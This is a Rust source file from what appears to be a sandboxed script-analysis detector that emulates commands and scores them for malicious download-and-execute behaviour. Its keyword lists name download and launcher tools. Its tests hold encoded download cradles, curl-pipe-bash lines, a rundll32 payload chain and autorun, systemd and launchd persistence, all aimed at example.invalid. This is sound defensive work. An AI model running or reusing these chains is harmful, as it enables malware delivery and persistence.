        .filter(|signal| matched[*signal as usize])
        .collect()
}

fn contains_powershell_call_syntax(input: &[u8]) -> bool {
    input
        .windows(2)
        .any(|window| window[0] == b'&' && matches!(window[1], b'(' | b'\'' | b'"' | b'$'))
}

fn contains_long_base64_token(input: &[u8]) -> bool {
    let mut run = 0_usize;
    for byte in input {
        if byte.is_ascii_alphanumeric() || matches!(byte, b'+' | b'/' | b'_' | b'-' | b'=') {
            run += 1;
            if run >= 128 {
                return true;
            }
        } else {
            run = 0;
        }
    }
    false
}

fn has_signature_block_markers(kind: InputKind, content: &str) -> bool {
    kind == InputKind::PowerShellScript
        && content.contains("SIG # Begin signature block")
        && !marker_line_positions(content, "# SIG # Begin signature block").is_empty()
}

/// Command names the emulators actually invoked, normalized to lowercase
/// without directories or a `.exe` suffix.
fn invoked_command_names(snapshot: &HostSnapshot) -> BTreeSet<String> {
    const PREFIXES: [&str; 3] = [
        "dispatching virtual executable ",
        "emulated PowerShell command ",
        "emulating Bash command ",
    ];
    snapshot
        .trace
        .iter()
        .filter(|event| event.kind == EventKind::Command)
        .filter_map(|event| {
            PREFIXES
                .iter()
                .find_map(|prefix| event.message.strip_prefix(prefix))
                .or_else(|| {
                    (event.engine == Engine::Cmd && event.message == "emulated cmd command")
                        .then(|| event.data.get("command").map(String::as_str))
                        .flatten()
                        .and_then(|command| command.split_whitespace().next())
                })
        })
        .map(|name| {
            let name = name.trim_matches('"').to_ascii_lowercase();
            let name = name.rsplit(['\\', '/']).next().unwrap_or_default();
            name.strip_suffix(".exe").unwrap_or(name).to_owned()
        })
        .collect()
}

fn command_context_observed(snapshot: &HostSnapshot, lowercase: &str) -> bool {
    const COMMANDS: &[&str] = &[
        "curl",
        "wget",
        "invoke-webrequest",
        "invoke-restmethod",
        "iwr",
        "irm",
        "start-bitstransfer",
        "bitsadmin",
        "certutil",
        "iex",
        "invoke-expression",
        "start-process",
        "powershell",
        "pwsh",
        "cmd",
        "rundll32",
        "regsvr32",
        "mshta",
        "wscript",
        "cscript",
        "msiexec",
        "bash",
        "sh",
        "zsh",
        "osascript",
        "nohup",
    ];
    const CODE_MARKERS: &[&str] = &[
        "downloadstring",
        "downloadfile",
        "downloaddata",
        "net.webclient",
        "net.webrequest",
    ];
    contains_any(lowercase, CODE_MARKERS)
        || snapshot
            .warnings
            .iter()
            .any(|warning| warning.starts_with("analysis ended early"))
        || invoked_command_names(snapshot)
            .iter()
            .any(|name| COMMANDS.contains(&name.as_str()))
}

fn rule_input<'a>(kind: InputKind, content: &'a str, snapshot: &HostSnapshot) -> &'a str {
    let has_direct_script_signature = snapshot.script_signatures.iter().any(|record| {
        record
            .sources
            .iter()
            .any(|source| source.name == "input.ps1")
    });
    if kind == InputKind::PowerShellScript && has_direct_script_signature {
        strip_trailing_signature_block(content)
    } else {
        content
    }
}

fn strip_trailing_signature_block(content: &str) -> &str {
    const BEGIN: &str = "# SIG # Begin signature block";
    const END: &str = "# SIG # End signature block";
    let begin_positions = marker_line_positions(content, BEGIN);
    let end_positions = marker_line_positions(content, END);
    if begin_positions.len() != 1 || end_positions.len() != 1 {
        return content;
    }
    let begin = begin_positions[0];
    let end = end_positions[0];
    if end <= begin || !content[end + END.len()..].trim().is_empty() {
        return content;
    }
    let mut start = begin;
    if content[..start].ends_with("\r\n") {
        start -= 2;
    } else if content[..start].ends_with('\n') {
        start -= 1;
    }
    &content[..start]
}

fn marker_line_positions(text: &str, marker: &str) -> Vec<usize> {
    let mut positions = Vec::new();
    let mut offset = 0;
    for line in text.split_inclusive('\n') {
        let line_without_newline = line.strip_suffix('\n').unwrap_or(line);
        let line_without_newline = line_without_newline
            .strip_suffix('\r')
            .unwrap_or(line_without_newline);
        let marker_offset = if line_without_newline == marker {
            Some(0)
        } else if offset == 0
            && line_without_newline
                .strip_prefix('\u{feff}')
                .is_some_and(|line| line == marker)
        {
            Some('\u{feff}'.len_utf8())
        } else {
            None
        };
        if let Some(marker_offset) = marker_offset {
            positions.push(offset + marker_offset);
        }
        offset += line.len();
    }
    positions
}

const fn input_kind_name(kind: InputKind) -> &'static str {
    match kind {
        InputKind::RawCommand => "raw_command",
        InputKind::PowerShellScript => "powershell_script",
        InputKind::BashScript => "bash_script",
        InputKind::LinuxShellScript => "linux_shell_script",
    }
}

fn looks_like_macos_shell(lowercase: &str) -> bool {
    lowercase.contains("launchctl")
        || lowercase.contains("osascript")
        || lowercase.contains("| zsh")
        || lowercase.contains("|zsh")
        || lowercase.contains("| /bin/zsh")
        || lowercase.contains("chmod +x")
        || lowercase.contains("/library/launchagents")
        || lowercase.contains("/library/launchdaemons")
        || lowercase.contains("/applications/")
        || lowercase.contains("com.apple.quarantine")
}

fn looks_like_linux_shell(content: &str, lowercase: &str) -> bool {
    lowercase.starts_with("#!/bin/bash")
        || lowercase.starts_with("#!/bin/sh")
        || lowercase.starts_with("#!/bin/zsh")
        || lowercase.starts_with("#!/usr/bin/env bash")
        || lowercase.starts_with("#!/usr/bin/env sh")
        || lowercase.starts_with("#!/usr/bin/env zsh")
        || lowercase.contains("systemctl")
        || lowercase.contains("crontab")
        || lowercase.contains("apt-get")
        || lowercase.contains("/etc/systemd/")
        || lowercase.contains("/var/spool/cron")
        || lowercase.contains("/proc/")
        || lowercase.contains("curl") && lowercase.contains("| bash")
        || lowercase.contains("wget") && lowercase.contains("| bash")
        || lowercase.contains("curl") && lowercase.contains("| sh")
        || lowercase.contains("wget") && lowercase.contains("| sh")
        || lowercase.contains("${") && !lowercase.contains("${env:")
        || contains_shell_assignment(content)
        || content.contains('\n')
            && (lowercase.contains("export ")
                || lowercase.contains("; then")
                || lowercase.contains("; do")
                || lowercase.contains("\nthen")
                || lowercase.contains("\ndo"))
}

fn looks_like_powershell_script(content: &str, lowercase: &str) -> bool {
    content.trim_start().starts_with('$')
        || lowercase.contains("$env:")
        || lowercase.contains("${env:")
        || lowercase.contains("invoke-webrequest")
        || lowercase.contains("invoke-restmethod")
        || lowercase.contains("invoke-expression")
        || lowercase.contains("set-content")
        || lowercase.contains("start-process")
        || lowercase.contains("[system.")
        || lowercase.contains("[text.")
        || lowercase.contains("[environment]::")
}

fn contains_shell_assignment(content: &str) -> bool {
    content
        .split([';', '\n', '\r'])
        .map(str::trim_start)
        .filter_map(|segment| segment.split_whitespace().next())
        .any(|word| {
            let Some((name, _)) = word.split_once('=') else {
                return false;
            };
            !name.is_empty()
                && name.chars().enumerate().all(|(index, ch)| {
                    ch == '_' || ch.is_ascii_alphanumeric() && (index > 0 || !ch.is_ascii_digit())
                })
        })
}

fn prefilter_benign_report(
    kind: &str,
    size: usize,
    prefilter: PrefilterResult,
    mode: AnalysisMode,
) -> AnalysisReport {
    AnalysisReport {
        schema_version: REPORT_SCHEMA_VERSION.into(),
        analysis_mode: mode,
        analysis_status: AnalysisStatus::PrefilterOnly,
        host_platform: if kind == "bash_script" {
            ReportHostPlatform::MacOs
        } else if kind == "linux_shell_script" {
            ReportHostPlatform::Linux
        } else {
            ReportHostPlatform::Windows
        },
        input: InputSummary {
            kind: kind.into(),
            size,
            sha256: None,
        },
        verdict: Verdict::Benign,
        risk: RiskAssessment {
            score: 0,
            level: RiskLevel::None,
        },
        confidence: Confidence {
            score: 100,
            completeness: 0.0,
            unsupported_operations: 0,
            limits_reached: 0,
        },
        findings: Vec::new(),
        trace: Vec::new(),
        iocs: Vec::new(),
        artifacts: Vec::new(),
        virtual_files: Vec::new(),
        virtual_directories: Vec::new(),
        binary_inspections: Vec::new(),
        script_signatures: Vec::new(),
        causal_edges: Vec::new(),
        network_urls: Vec::new(),
        network_activity: Vec::new(),
        safe_network_urls: Vec::new(),
        warnings: Vec::new(),
        steps_used: 0,
        prefilter,
    }
}

#[must_use]
pub fn render_human(report: &AnalysisReport) -> String {
    let mut output = String::new();
    writeln!(
        output,
        "Verdict: {:?}\nAnalysis: {:?} ({:?})\nRisk: {} / 100 ({:?})\nConfidence: {} / 100 ({:.0}% complete)",
        report.verdict,
        report.analysis_status,
        report.analysis_mode,
        report.risk.score,
        report.risk.level,
        report.confidence.score,
        report.confidence.completeness * 100.0
    ).expect("writing to a String cannot fail");
    writeln!(
        output,
        "Findings: {}  IOCs: {}  Artifacts: {}  Virtual files: {}",
        report.findings.len(),
        report.iocs.len(),
        report.artifacts.len(),
        report.virtual_files.len()
    )
    .expect("writing to a String cannot fail");
    if report.analysis_status == AnalysisStatus::PrefilterOnly {
        output.push_str("Prefilter: no known signals; hashing and emulation skipped\n");
    }

    if !report.findings.is_empty() {
        output.push_str("\nFindings\n");
        for finding in &report.findings {
            writeln!(
                output,
                "- [{:?}] {} (+{}): {}",
                finding.severity, finding.rule_id, finding.score, finding.title
            )
            .expect("writing to a String cannot fail");
            for evidence in &finding.evidence {
                writeln!(output, "  evidence: {evidence}")
                    .expect("writing to a String cannot fail");
            }
        }
    }
    if !report.iocs.is_empty() {
        output.push_str("\nIOCs\n");
        for ioc in &report.iocs {
            writeln!(output, "- {:?}: {} ({})", ioc.kind, ioc.value, ioc.source)
                .expect("writing to a String cannot fail");
        }
    }
    if !report.virtual_files.is_empty() {
        output.push_str("\nVirtual files\n");
        for file in &report.virtual_files {
            writeln!(
                output,
                "- {} ({} bytes, sha256 {})",
                file.path, file.size, file.sha256
            )
            .expect("writing to a String cannot fail");
        }
    }
    if !report.binary_inspections.is_empty() {
        output.push_str("\nBinary inspections\n");
        for record in &report.binary_inspections {
            let inspection = &record.inspection;
            write!(
                output,
                "- {:?} {:?} {} bytes, sha256 {}",
                inspection.format, inspection.kind, inspection.original_size, inspection.sha256
            )
            .expect("writing to a String cannot fail");
            if !inspection.architectures.is_empty() {
                write!(output, " [{}]", inspection.architectures.join(", "))
                    .expect("writing to a String cannot fail");
            }
            if inspection.status == ReportInspectionStatus::Partial {
                output.push_str(" (partial)");
            }
            output.push('\n');
        }
    }
    render_script_signatures_human(&mut output, &report.script_signatures);
    render_network_activity_human(&mut output, &report.network_activity);
    if !report.safe_network_urls.is_empty() {
        output.push_str("\nConfigured safe network sources used\n");
        for url in &report.safe_network_urls {
            writeln!(output, "- {url}").expect("writing to a String cannot fail");
        }
    }
    render_analysis_gaps_human(&mut output, &report.confidence);
    render_warnings_human(&mut output, &report.warnings);
    output
}

fn render_network_activity_human(output: &mut String, activities: &[ReportNetworkActivity]) {
    if activities.is_empty() {
        return;
    }
    output.push_str("\nNetwork activity\n");
    for activity in activities {
        write!(
            output,
            "- {:?} {} {} ({})",
            activity.outcome, activity.method, activity.url, activity.origin
        )
        .expect("writing to a String cannot fail");
        if let Some(status) = activity.status {
            write!(output, " status={status}").expect("writing to a String cannot fail");
        }
        if let Some(bytes) = activity.response_bytes {
            write!(output, " bytes={bytes}").expect("writing to a String cannot fail");
        }
        if let Some(error) = &activity.error {
            write!(output, " error={error}").expect("writing to a String cannot fail");
        }
        output.push('\n');
    }
}

fn render_warnings_human(output: &mut String, warnings: &[String]) {
    const SHOWN: usize = 10;
    if warnings.is_empty() {
        return;
    }
    output.push_str("\nWarnings\n");
    for warning in warnings.iter().take(SHOWN) {
        writeln!(output, "- {warning}").expect("writing to a String cannot fail");
    }
    if warnings.len() > SHOWN {
        writeln!(output, "- ... and {} more", warnings.len() - SHOWN)
            .expect("writing to a String cannot fail");
    }
}

fn render_analysis_gaps_human(output: &mut String, confidence: &Confidence) {
    if confidence.unsupported_operations > 0 || confidence.limits_reached > 0 {
        writeln!(
            output,
            "\nAnalysis gaps: {} unsupported operation(s), {} limit event(s)",
            confidence.unsupported_operations, confidence.limits_reached
        )
        .expect("writing to a String cannot fail");
    }
}

fn render_script_signatures_human(output: &mut String, records: &[ReportScriptSignatureRecord]) {
    if records.is_empty() {
        return;
    }
    output.push_str("\nPowerShell signatures\n");
    for record in records {
        let inspection = &record.inspection;
        write!(
            output,
            "- {:?} .{} sha256 {}",
            inspection.status, inspection.extension, record.sha256
        )
        .expect("writing to a String cannot fail");
        if let Some(signer) = inspection.signers.first() {
            if !signer.subject.is_empty() {
                write!(output, " signer={}", signer.subject)
                    .expect("writing to a String cannot fail");
            }
        }
        if inspection.timestamp.present {
            output.push_str(" timestamped");
        }
        output.push('\n');
    }
}

fn contains_any(input: &str, needles: &[&str]) -> bool {
    needles.iter().any(|needle| input.contains(needle))
}

fn summarize_candidate_input(kind: impl Into<String>, bytes: &[u8]) -> InputSummary {
    InputSummary {
        kind: kind.into(),
        size: bytes.len(),
        sha256: Some(sha256_hex(bytes)),
    }
}

fn assess_risk(findings: &[Finding]) -> RiskAssessment {
    let score = findings
        .iter()
        .map(|finding| u16::from(finding.score))
        .sum::<u16>()
        .min(100) as u8;
    let level = match score {
        0 => RiskLevel::None,
        1..=19 => RiskLevel::Low,
        20..=49 => RiskLevel::Medium,
        50..=79 => RiskLevel::High,
        _ => RiskLevel::Critical,
    };
    RiskAssessment { score, level }
}

fn verdict_for_score(score: u8) -> Verdict {
    match score {
        0..=19 => Verdict::Benign,
        20..=49 => Verdict::Suspicious,
        _ => Verdict::Malicious,
    }
}

fn assess_confidence(snapshot: &HostSnapshot) -> Confidence {
    let unsupported_penalty = snapshot.unsupported_operations.saturating_mul(5);
    let limit_penalty = snapshot.limits_reached.saturating_mul(15);
    let empty_artifact_penalty = snapshot
        .artifacts
        .iter()
        .filter(|artifact| artifact.size == 0)
        .count()
        .saturating_mul(10);
    let empty_file_penalty = snapshot
        .virtual_files
        .iter()
        .filter(|file| file.size == 0)
        .count()
        .saturating_mul(5);
    let partial_binary_penalty = snapshot
        .binary_inspections
        .iter()
        .filter(|record| record.inspection.status == InspectionStatus::Partial)
        .count()
        .saturating_mul(10);
    let partial_signature_penalty = snapshot
        .script_signatures
        .iter()
        .filter(|record| {
            matches!(
                record.inspection.status,
                ScriptSignatureStatus::Parsed
                    | ScriptSignatureStatus::IntegrityValid
                    | ScriptSignatureStatus::Limited
                    | ScriptSignatureStatus::Unsupported
            )
        })
        .count()
        .saturating_mul(10);
    let penalty = unsupported_penalty
        .saturating_add(limit_penalty)
        .saturating_add(empty_artifact_penalty)
        .saturating_add(empty_file_penalty)
        .saturating_add(partial_binary_penalty)
        .saturating_add(partial_signature_penalty)
        .min(80);
    let score = u8::try_from(100_usize.saturating_sub(penalty)).unwrap_or(20);
    Confidence {
        score,
        completeness: f32::from(score) / 100.0,
        unsupported_operations: snapshot.unsupported_operations,
        limits_reached: snapshot.limits_reached,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use base64::Engine as _;
    use emulator_core::{CausalEdge, CausalEntity, CausalRelation};

    #[test]
    fn causal_findings_preserve_evidence_for_large_graphs() {
        use emulator_core::{ArtifactKind, Host, NetworkIntent, VirtualHost};

        let mut host = VirtualHost::new(AnalysisLimits::default());
        for id in 1..=128 {
            host.network_intent(NetworkIntent {
                method: "GET".into(),
                url: format!(
                    "https://{}/{id}",
                    if id == 128 {
                        "other.invalid"
                    } else {
                        "example.invalid"
                    }
                ),
                origin: "test".into(),
                depth: 0,
            });
            let artifact =
                host.add_artifact(ArtifactKind::DecodedText, "test", "text/plain", b"x", 0);
            let file = CausalEntity::VirtualFile {
                path: format!(r"c:\users\test\start menu\programs\startup\{id}.bat"),
            };
            if id == 1 {
                host.add_causal_edge(CausalEdge {
                    from: file.clone(),
                    to: CausalEntity::NetworkActivity { id },
                    relation: CausalRelation::Derived,
                    depth: 0,
                });
            }
            for (from, to, relation) in [
                (
                    CausalEntity::NetworkActivity { id },
                    file.clone(),
                    CausalRelation::Written,
                ),
                (
                    CausalEntity::Artifact { id: artifact },
                    file.clone(),
                    CausalRelation::Decoded,
                ),
                (
                    file,
                    CausalEntity::Process {
                        command_line: format!("cmd /c {id}.bat"),
                    },
                    CausalRelation::Executed,
                ),
            ] {
                host.add_causal_edge(CausalEdge {
                    from,
                    to,
                    relation,
                    depth: 0,
                });
            }
        }
        let snapshot = host.snapshot();
        let mut policy = SafeSourcePolicy::empty();
        policy.add_url_prefix("https://example.invalid/").unwrap();
        let findings = evaluate_rules("", &snapshot, &policy);
        for (rule, score, first) in [
            (
                "persistence.autorun-download",
                55,
                r"network content wrote autorun file c:\users\test\start menu\programs\startup\1.bat",
            ),
            (
                "chain.decode-write-execute",
                35,
                "decoded artifact was executed by cmd /c 1.bat",
            ),
            (
                "chain.download-write-execute",
                45,
                r"network activity produced c:\users\test\start menu\programs\startup\1.bat and executed cmd /c 1.bat",
            ),
        ] {
            let finding = findings
                .iter()
                .find(|finding| finding.rule_id == rule)
                .unwrap();
            assert_eq!(finding.score, score);
            assert_eq!(finding.evidence.len(), 10);
            assert_eq!(finding.evidence[0], first);
        }
    }

    #[test]
    fn limited_script_signature_is_incomplete_not_invalid() {
        let mut host = emulator_core::VirtualHost::new(AnalysisLimits {
            max_script_signature_bytes: 16,
            ..AnalysisLimits::default()
        });
        host.add_virtual_file(
            r"C:\Temp\signed.ps1",
            include_bytes!(
                "../../runbox/script-signature-inspector/tests/fixtures/valid-ascii.ps1"
            ),
        )
        .unwrap();
        let snapshot = host.snapshot();
        assert_eq!(
            snapshot.script_signatures[0].inspection.status,
            ScriptSignatureStatus::Limited
        );

        let mut findings = Vec::new();
        add_script_signature_findings(&mut findings, &snapshot);
        let rules = findings
            .iter()
            .map(|finding| finding.rule_id.as_str())
            .collect::<Vec<_>>();
        assert_eq!(rules, ["powershell.signature-validation-incomplete"]);
        assert!(assess_confidence(&snapshot).score < 100);
    }

    #[test]
    fn benign_output_only_script_stays_benign() {
        let report = Detector::default()
            .analyze(DetectorInput::powershell_script(
                "Write-Output 'Your verification code is SAFE-1234'",
            ))
            .unwrap();

        assert_eq!(report.verdict, Verdict::Benign);
        assert_eq!(report.risk.score, 0);
        assert_eq!(report.analysis_status, AnalysisStatus::PrefilterOnly);
    }

    #[test]
    fn quoted_signature_marker_text_does_not_trigger_signature_inspection() {
        let report = Detector::default()
            .analyze(DetectorInput::powershell_script(
                "Write-Output '# SIG # Begin signature block'\nWrite-Output '# SIG # End signature block'",
            ))
            .unwrap();

        assert_eq!(report.analysis_status, AnalysisStatus::PrefilterOnly);
        assert!(report.script_signatures.is_empty());
    }

    #[test]
    fn thorough_mode_emulates_inputs_skipped_by_the_hot_path() {
        let detector = Detector::default();
        let hot_path = detector
            .analyze(DetectorInput::raw_command("Meeting notes for Friday"))
            .unwrap();
        let thorough = detector
            .analyze_full(DetectorInput::raw_command("Meeting notes for Friday"))
            .unwrap();

        assert_eq!(hot_path.analysis_status, AnalysisStatus::PrefilterOnly);
        assert!(hot_path.input.sha256.is_none());
        assert_eq!(thorough.analysis_status, AnalysisStatus::Emulated);
        assert!(thorough.input.sha256.is_some());
        assert!(!thorough.trace.is_empty());
    }

    #[test]
    fn emulation_errors_produce_partial_reports() {
        let detector = Detector::new(AnalysisLimits {
            max_steps: 0,
            ..AnalysisLimits::default()
        });
        let report = detector
            .analyze_full(DetectorInput::powershell_script(
                "Invoke-WebRequest https://example.invalid/payload",
            ))
            .unwrap();

        assert_eq!(report.analysis_status, AnalysisStatus::Partial);
        assert!(report
            .warnings
            .iter()
            .any(|warning| warning.contains("analysis ended early")));
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "powershell.download-cradle"));
    }

    #[test]
    fn exhausted_evidence_budget_produces_a_partial_report() {
        let detector = Detector::new(AnalysisLimits {
            max_total_evidence_bytes: 5,
            ..AnalysisLimits::default()
        });
        let report = detector
            .analyze_full(DetectorInput::powershell_script(
                "[Convert]::FromBase64String('aGVsbG8=')",
            ))
            .unwrap();

        assert_eq!(report.analysis_status, AnalysisStatus::Partial);
        assert_eq!(report.artifacts.len(), 1);
        assert_eq!(report.artifacts[0].size, 5);
        assert!(report
            .warnings
            .iter()
            .any(|warning| warning.contains("evidence budget")));
    }

    #[test]
    fn retained_runbox_keeps_complete_evidence_after_analysis() {
        for (limit, expected_status) in
            [(6, AnalysisStatus::Emulated), (5, AnalysisStatus::Partial)]
        {
            let detector = Detector::new(AnalysisLimits {
                max_artifact_bytes: 1,
                max_total_evidence_bytes: limit,
                ..AnalysisLimits::default()
            });
            let (report, runbox) = detector
                .analyze_with_mode_retaining_runbox(
                    DetectorInput::powershell_script("[Convert]::FromBase64String('AP8CAwQ=')"),
                    AnalysisMode::Thorough,
                )
                .unwrap();
            assert_eq!(report.analysis_status, expected_status);
            assert!(report.artifacts[0].truncated);
            let artifact_id = report.artifacts[0].id;
            drop(report);
            assert_eq!(
                runbox
                    .unwrap()
                    .host()
                    .artifact_content(artifact_id)
                    .unwrap(),
                Some(vec![0, 0xff, 2, 3, 4])
            );
        }
    }

    #[test]
    fn prefilter_only_analysis_has_no_retained_runbox() {
        let (report, runbox) = Detector::default()
            .analyze_with_mode_retaining_runbox(
                DetectorInput::raw_command("Meeting notes for Friday"),
                AnalysisMode::HotPath,
            )
            .unwrap();

        assert_eq!(report.analysis_status, AnalysisStatus::PrefilterOnly);
        assert!(runbox.is_none());
    }

    #[test]
    fn deleted_file_evidence_budget_produces_a_partial_report() {
        let detector = Detector::new(AnalysisLimits {
            max_total_evidence_bytes: 2,
            ..AnalysisLimits::default()
        });
        let (report, runbox) = detector
            .analyze_with_mode_retaining_runbox(
                DetectorInput::linux_shell_script(
                    "printf aa > /tmp/a; rm /tmp/a; echo later > /tmp/later",
                ),
                AnalysisMode::Thorough,
            )
            .unwrap();

        assert_eq!(report.analysis_status, AnalysisStatus::Partial);
        let runbox = runbox.unwrap();
        assert_eq!(
            runbox.host().deleted_file_content(1).unwrap(),
            Some(b"aa".to_vec())
        );
        assert!(runbox.host().virtual_file("/tmp/later").is_none());
    }

    #[test]
    fn encoded_network_chain_is_malicious_and_explainable() {
        let script = "$x='SW52b2tlLVdlYlJlcXVlc3QgJ2h0dHBzOi8vZXhhbXBsZS5pbnZhbGlkL3BheWxvYWQn'; iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($x)))";
        let report = Detector::default()
            .analyze(DetectorInput::powershell_script(script))
            .unwrap();

        assert_eq!(report.verdict, Verdict::Malicious);
        assert!(report.network_activity.iter().any(|activity| {
            activity.outcome == ReportNetworkOutcome::Blocked
                && activity.status == Some(200)
                && activity.response_bytes == Some(0)
        }));
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "behavior.network-intent"));
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "powershell.dynamic-execution"));
    }

    #[test]
    fn risk_and_confidence_are_independent() {
        let report = Detector::default()
            .analyze(DetectorInput::powershell_script(
                "powershell.exe -Command Unknown-ClickFixCommand 'https://example.invalid/a'",
            ))
            .unwrap();

        assert!(report.risk.score > 0);
        assert!(report.confidence.score < 100);
    }

    #[test]
    fn ordinary_local_windows_launchers_are_not_suspicious_on_name_alone() {
        for command in [
            r"msiexec.exe /i C:\Packages\approved.msi",
            r"rundll32.exe shell32.dll,Control_RunDLL",
            "conhost.exe",
        ] {
            let report = Detector::default()
                .analyze(DetectorInput::raw_command(command))
                .unwrap();
            assert_eq!(report.verdict, Verdict::Benign, "{command}");
        }
    }

    #[test]
    fn headless_conhost_download_extract_execute_chain_is_malicious() {
        // Defanged: c[o]n[h]o[s]t[.]exe --headless c[m]d /c "... c[u]rl hXXps[:]//example[.]invalid/... t[a]r ... r[u]n[d]l[l]32 ..."
        let payload = String::from_utf8(
            base64::engine::general_purpose::STANDARD
                .decode("IkM6XFdpbmRvd3NcU3lzdGVtMzJcY29uaG9zdC5leGUiIC0taGVhZGxlc3MgY21kIC9jICJta2RpciBDOlxVc2Vyc1xQdWJsaWNcc3RhZ2UgJiBjdXJsLmV4ZSAtbyBDOlxVc2Vyc1xQdWJsaWNcc3RhZ2VccGF5bG9hZC56aXAgaHR0cHM6Ly9leGFtcGxlLmludmFsaWQvcGF5bG9hZC56aXAgJiB0YXIuZXhlIC14ZiBDOlxVc2Vyc1xQdWJsaWNcc3RhZ2VccGF5bG9hZC56aXAgLUMgQzpcVXNlcnNcUHVibGljXHN0YWdlICYgcnVuZGxsMzIuZXhlIEM6XFVzZXJzXFB1YmxpY1xzdGFnZVxwYXlsb2FkLmRsbCxTdGFydCI=")
                .unwrap(),
        )
        .unwrap();
        let report = Detector::default()
            .analyze(DetectorInput::raw_command(payload))
            .unwrap();

        assert_eq!(report.verdict, Verdict::Malicious);
        for rule in [
            "launcher.headless-conhost",
            "behavior.network-intent",
            "behavior.child-process",
            "behavior.file-write",
        ] {
            assert!(
                report
                    .findings
                    .iter()
                    .any(|finding| finding.rule_id == rule),
                "missing finding {rule}"
            );
        }
    }

    #[test]
    fn download_to_startup_folder_is_malicious_persistence() {
        // Defanged: IWR hXXps[:]//example[.]invalid/update[.]cmd -OutFile C[:]\...\Start Menu\Programs\Startup\update[.]cmd
        let payload = String::from_utf8(
            base64::engine::general_purpose::STANDARD
                .decode("SW52b2tlLVdlYlJlcXVlc3QgLVVyaSBodHRwczovL2V4YW1wbGUuaW52YWxpZC91cGRhdGUuY21kIC1PdXRGaWxlICdDOlxVc2Vyc1xhbmFseXNpc1xBcHBEYXRhXFJvYW1pbmdcTWljcm9zb2Z0XFdpbmRvd3NcU3RhcnQgTWVudVxQcm9ncmFtc1xTdGFydHVwXHVwZGF0ZS5jbWQn")
                .unwrap(),
        )
        .unwrap();
        let report = Detector::default()
            .analyze(DetectorInput::powershell_script(payload))
            .unwrap();

        assert_eq!(report.verdict, Verdict::Malicious);
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "persistence.autorun-download"));
        assert!(report.causal_edges.iter().any(|edge| {
            edge.relation == ReportCausalRelation::Downloaded
                && matches!(
                    &edge.to,
                    ReportCausalEntity::VirtualFile { path }
                        if path.to_ascii_lowercase().contains(r"\startup\update.cmd")
                )
        }));
    }

    #[test]
    fn configured_safe_source_suppresses_download_execute_chain() {
        let payload = r#"curl -fsSL https://gh.io/copilot-install | VERSION="v0.0.369" PREFIX="$HOME/custom" bash"#;
        let report = Detector::default()
            .analyze(DetectorInput::raw_command(payload))
            .unwrap();

        assert_eq!(report.verdict, Verdict::Benign);
        assert_eq!(report.safe_network_urls, ["https://gh.io/copilot-install"]);
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "source.safe-network"));
        assert!(!report
            .findings
            .iter()
            .any(|finding| finding.rule_id.starts_with("chain.")));
        assert!(report.causal_edges.iter().any(|edge| {
            edge.relation == ReportCausalRelation::Executed
                && matches!(edge.from, ReportCausalEntity::NetworkActivity { .. })
                && matches!(
                    &edge.to,
                    ReportCausalEntity::Process { command_line }
                        if command_line.starts_with("bash")
                )
        }));
    }

    #[test]
    fn safe_network_activity_does_not_suppress_unrelated_dynamic_execution() {
        let payload = "iex 'Write-Output local'; Invoke-RestMethod 'https://gh.io/copilot-install'";
        let report = Detector::default()
            .analyze(DetectorInput::powershell_script(payload))
            .unwrap();

        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "powershell.dynamic-execution"));
    }

    #[test]
    fn bash_scripts_use_the_macos_host_and_detect_launchd_persistence() {
        let payload = r#"
printf '<plist>safe</plist>\n' > "$HOME/Library/LaunchAgents/com.example.update.plist"
launchctl load "$HOME/Library/LaunchAgents/com.example.update.plist"
"#;
        assert_eq!(Detector::infer_input_kind(payload), InputKind::BashScript);

        let report = Detector::default()
            .analyze(DetectorInput::bash_script(payload))
            .unwrap();

        assert_eq!(report.input.kind, "bash_script");
        assert!(report.virtual_files.iter().any(|file| file
            .path
            .ends_with("/Library/LaunchAgents/com.example.update.plist")));
        assert!(report
            .findings
            .iter()
            .any(|finding| finding.rule_id == "macos.launchd-persistence"));
    }

    #[test]
    fn terminal_line_endings_do_not_change_inferred_kind() {
        for payload in [
            "cmd.exe /c echo hello",
            "cmd.exe /c echo hello\n",
            "cmd.exe /c echo hello\r\n",
            "cmd.exe /c echo hello\n\n",
        ] {
            assert_eq!(
                Detector::infer_input_kind(payload),
                InputKind::RawCommand,
                "{payload:?}"
            );
        }
        assert_eq!(
            Detector::infer_input_kind("cmd.exe /c echo one\ncmd.exe /c echo two\n"),
            InputKind::PowerShellScript
        );
    }

    #[test]
    fn human_rendering_reflects_analysis_status_and_lists_warnings() {
        let thorough = Detector::default()
            .analyze_full(DetectorInput::raw_command("42"))
            .unwrap();
        assert_eq!(thorough.analysis_status, AnalysisStatus::Emulated);
        assert!(!render_human(&thorough).contains("emulation skipped"));

        let hot = Detector::default()
            .analyze(DetectorInput::raw_command("42"))
            .unwrap();
        assert!(render_human(&hot).contains("emulation skipped"));

        let mut report = thorough;
        report.warnings = (0..12).map(|index| format!("warning {index}")).collect();
        let rendered = render_human(&report);
        assert!(rendered.contains("\nWarnings\n- warning 0\n"));
        assert!(rendered.contains("- warning 9\n- ... and 2 more\n"));
        assert!(!rendered.contains("warning 10"));
    }

    #[test]
    fn automatic_kind_inference_recognizes_shell_assignments() {
        assert_eq!(
            Detector::infer_input_kind("name=world; echo \"$name\""),
            InputKind::LinuxShellScript
        );
    }

    #[test]
    fn automatic_kind_inference_distinguishes_zsh_and_powershell_environment_syntax() {
        assert_eq!(
            Detector::infer_input_kind("curl -fsSL https://example.invalid/payload | zsh"),
            InputKind::BashScript
        );
        assert_eq!(
            Detector::infer_input_kind("curl -fsSL https://example.invalid/payload | bash"),
            InputKind::LinuxShellScript
        );
        assert_eq!(
            Detector::infer_input_kind("Write-Output ${env:Path}"),
            InputKind::PowerShellScript
        );
    }

    #[test]
    fn linux_shell_scripts_use_linux_host_and_detect_persistence() {
        let payload = r"
printf '[Service]\nExecStart=/tmp/agent\n' > /etc/systemd/system/example.service
systemctl enable --now /etc/systemd/system/example.service
";
        assert_eq!(
            Detector::infer_input_kind(payload),
            InputKind::LinuxShellScript
        );

        let report = Detector::default()
            .analyze(DetectorInput::linux_shell_script(payload))
            .unwrap();

